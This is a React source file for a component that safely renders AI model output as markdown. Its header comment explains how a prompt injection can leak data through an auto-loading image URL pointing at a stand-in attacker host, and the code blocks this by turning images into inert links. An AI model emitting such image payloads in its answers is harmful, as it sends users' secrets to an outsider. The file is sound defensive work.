import ReactMarkdown, { type Components } from "react-markdown";
import remarkGfm from "remark-gfm";

/**
 * Markdown for model output, which is untrusted: the model read web pages and
 * documents that anyone could have written (P1-10).
 *
 * Images are the problem. `![](https://attacker.example/?q=<secret>)` in an
 * answer makes the browser fetch that URL the moment it renders -- no click
 * -- so a prompt injection can smuggle data out in the query string. Here an
 * image renders as a plain link that loads nothing until the user chooses to
 * open it. The site CSP (vercel.json, img-src 'self') is the second layer.
 *
 * Raw HTML stays off (react-markdown's default), and its default urlTransform
 * already drops javascript:/data: links; links open in a new tab without a
 * referrer or opener.
 */
function ImageAsLink({ src, alt }: { src?: string; alt?: string }) {
  if (!src) return null;
  return (
    <a href={src} target="_blank" rel="noopener noreferrer nofollow" data-blocked-image>
      [image: {alt || "untitled"}]
    </a>
  );
}

function ExternalLink({ href, children }: { href?: string; children?: React.ReactNode }) {
  return (
    <a href={href} target="_blank" rel="noopener noreferrer nofollow">
      {children}
    </a>
  );
}

const PLUGINS = [remarkGfm];
const COMPONENTS: Components = { img: ImageAsLink, a: ExternalLink };

export function SafeMarkdown({ children }: { children: string }) {
  return (
    <ReactMarkdown remarkPlugins={PLUGINS} components={COMPONENTS}>
      {children}
    </ReactMarkdown>
  );
}
